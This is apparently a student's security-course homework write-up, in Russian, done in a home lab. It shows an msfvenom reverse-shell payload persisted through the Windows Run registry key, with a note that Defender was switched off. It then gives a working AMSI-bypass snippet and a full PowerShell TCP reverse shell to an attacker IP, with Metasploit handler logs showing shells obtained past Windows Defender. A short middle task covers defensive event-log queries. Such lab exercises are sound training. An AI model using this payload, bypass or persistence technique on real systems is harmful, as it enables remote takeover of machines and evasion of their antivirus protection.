# course-homework7

### Task 1

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST= ip кали LPORT=4444 -f exe -o reverse.exe
```

Потом поднимаем сервер на kali и загружаем reverse.exe на шинду через wget

---

В реестре переходим по пути:

```
HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Run
```

Создаем "String Value" в параметры пишем путь к reverse.exe
Поднимаем слушатель (nc -lnvp 4444) на kali
Получаем reverse shell
Есть косяк с Microsoft Defender, если он включен, он будет удалять reverse.exe и ничего не получится)
P.S я его вырубил сразу же
Можно установить **Defender Control** и жить спокойно

---

```bash
 nc -lnvp 4444
listening on [any] 4444 ...
connect to [192.168.100.102] from (UNKNOWN) [192.168.100.104] 49680
Microsoft Windows [Version 10.0.26100.1742]
(c) Microsoft Corporation. All rights reserved.

C:\Windows\System32>whoami
whoami
win11\user

C:\Windows\System32>ipconfig
ipconfig

Windows IP Configuration


Ethernet adapter Ethernet:

   Connection-specific DNS Suffix  . :
   Link-local IPv6 Address . . . . . : fe80::42e5:4ea8:4fcf:c349%14
   IPv4 Address. . . . . . . . . . . : 192.168.100.104
   Subnet Mask . . . . . . . . . . . : 255.255.255.0
   Default Gateway . . . . . . . . . : fe80::1%14
                                       192.168.100.1

C:\Windows\System32>
```

```bash
Get-NetTCPConnection -RemoteAddress 192.168.100.102 | ForEach-Object {                          >>     $proc = Get-Process -Id $_.OwningProcess                                                                         >>     [PSCustomObject]@{                                                                                               >>         Time          = (Get-Date)everse.exe                                                                         >>         ProcessName   = $proc.Name                                                                                   >>         Executable    = $proc.Path                                                                                   >>         LocalPort     = $_.LocalPort                                                                                 >>         RemoteAddress = $_.RemoteAddress                                                                             >>         State         = $_.State                                                                                     >>     }                                                                                                                >> } | Format-Listem32>                                                                                                                                                                                                                                                                                                                                                 Time          : 5/12/2026 3:12:14 AM                                                                                    ProcessName   : reverse                                                                                                 Executable    : C:\Windows\System32\reverse.exe                                                                         LocalPort     : 49679                                                                                                   RemoteAddress : 192.168.100.102                                                                                         State         : Established

```

нашел скрипт и по нему уже айпи машины с которой подключен и каким файлом
сам лог (ивент ) не нашел )

---

### Task 2

```bash
$log = "C:\temp\process_monitor_log.txt"

while ($true) {
    $snapshot = Get-Process | Select-Object Name, Id, StartTime

    "--- Отчет за $((Get-Date).ToString()) ---" | Out-File -FilePath $log -Append
    $snapshot | Out-File -FilePath $log -Append

    Start-Sleep -Seconds 300
}
```

Найти запись о создании службы:

```
Get-WinEvent -LogName System | Where-Object { $_.Id -eq 7045 -and $_.Message -match "ProcWatcher" } | Select-Object TimeCreated, Message | Format-List
```

Найти записи о запусках и остановках:

```
Get-WinEvent -LogName System | Where-Object { $_.Id -eq 7036 -and $_.Message -match "ProcWatcher" } | Select-Object TimeCreated, Message
```

Проверить, остались ли записи от NSSM в журнале приложений:

```
Get-WinEvent -LogName Application | Where-Object { $_.Source -eq "nssm" -and $_.Message -match "ProcWatcher" } | Select-Object TimeCreated, Id, Message
```

---

### Task 3

Использовал атаку (Fileless Attack)
Для начала мы выключили AMSI

```powershell
$n = 'System.Management.Automation.Amsi'; $u = 'Utils'
$a = [Ref].Assembly.GetType("$n$u")
$b = $a.GetField('amsiInitFailed','NonPublic,Static')
$b.SetValue($null,$true)
```

После чего отправили этот код для получения reverse shell

```powershell
$n = 'System.Management.Automation.Amsi'; $u = 'Utils'
$a = [Ref].Assembly.GetType("$n$u")
$b = $a.GetField('amsiInitFailed','NonPublic,Static')
$b.SetValue($null,$true)

$ip = '192.168.100.102'
$port = 4444
$c = New-Object System.Net.Sockets.TCPClient($ip, $port)
$t = $c.GetStream()
[byte[]]$b_buf = 0..65535|%{0}
while(($i = $t.Read($b_buf, 0, $b_buf.Length)) -ne 0){
    $data = (New-Object System.Text.ASCIIEncoding).GetString($b_buf, 0, $i)
    $res = (iex $data 2>&1 | Out-String)
    $msg = $res + 'PS ' + (pwd).Path + '> '
    $s_byt = ([text.encoding]::ASCII).GetBytes($msg)
    $t.Write($s_byt, 0, $s_byt.Length)
    $t.Flush()
}
$c.Close()
```

Есть минус, так как antimalware scan interface отключается только в этом окне

---

Далее поднял в metasploit слушатель, отправил блок кода выше в консоль и получил reverse shell, обойдя windows defender

Это вид с атакующей машины:

```bash
┌──(broke㉿kali)-[~]
└─$ msfconsole -q
msf > set LPORT 4444
LPORT => 4444
msf > set LHOST 192.168.100.102
LHOST => 192.168.100.102
msf > set payload windows/shell/reverse_tcp
payload => windows/shell/reverse_tcp
msf > use exploit/multi/handler
[*] Using configured payload windows/shell/reverse_tcp
msf exploit(multi/handler) > run
[*] Started reverse TCP handler on 192.168.100.102:4444
[*] Sending stage (240 bytes) to 192.168.100.104
[*] Command shell session 1 opened (192.168.100.102:4444 -> 192.168.100.104:49711) at 2026-05-12 13:19:28 -0500


Shell Banner:
PS C:\WINDOWS\system32>
-----

PS C:\WINDOWS\system32> Get-MpComputerStatus | Select-Object RealTimeProtectionEnabled

RealTimeProtectionEnabled
-------------------------
                     True


PS C:\WINDOWS\system32>
```

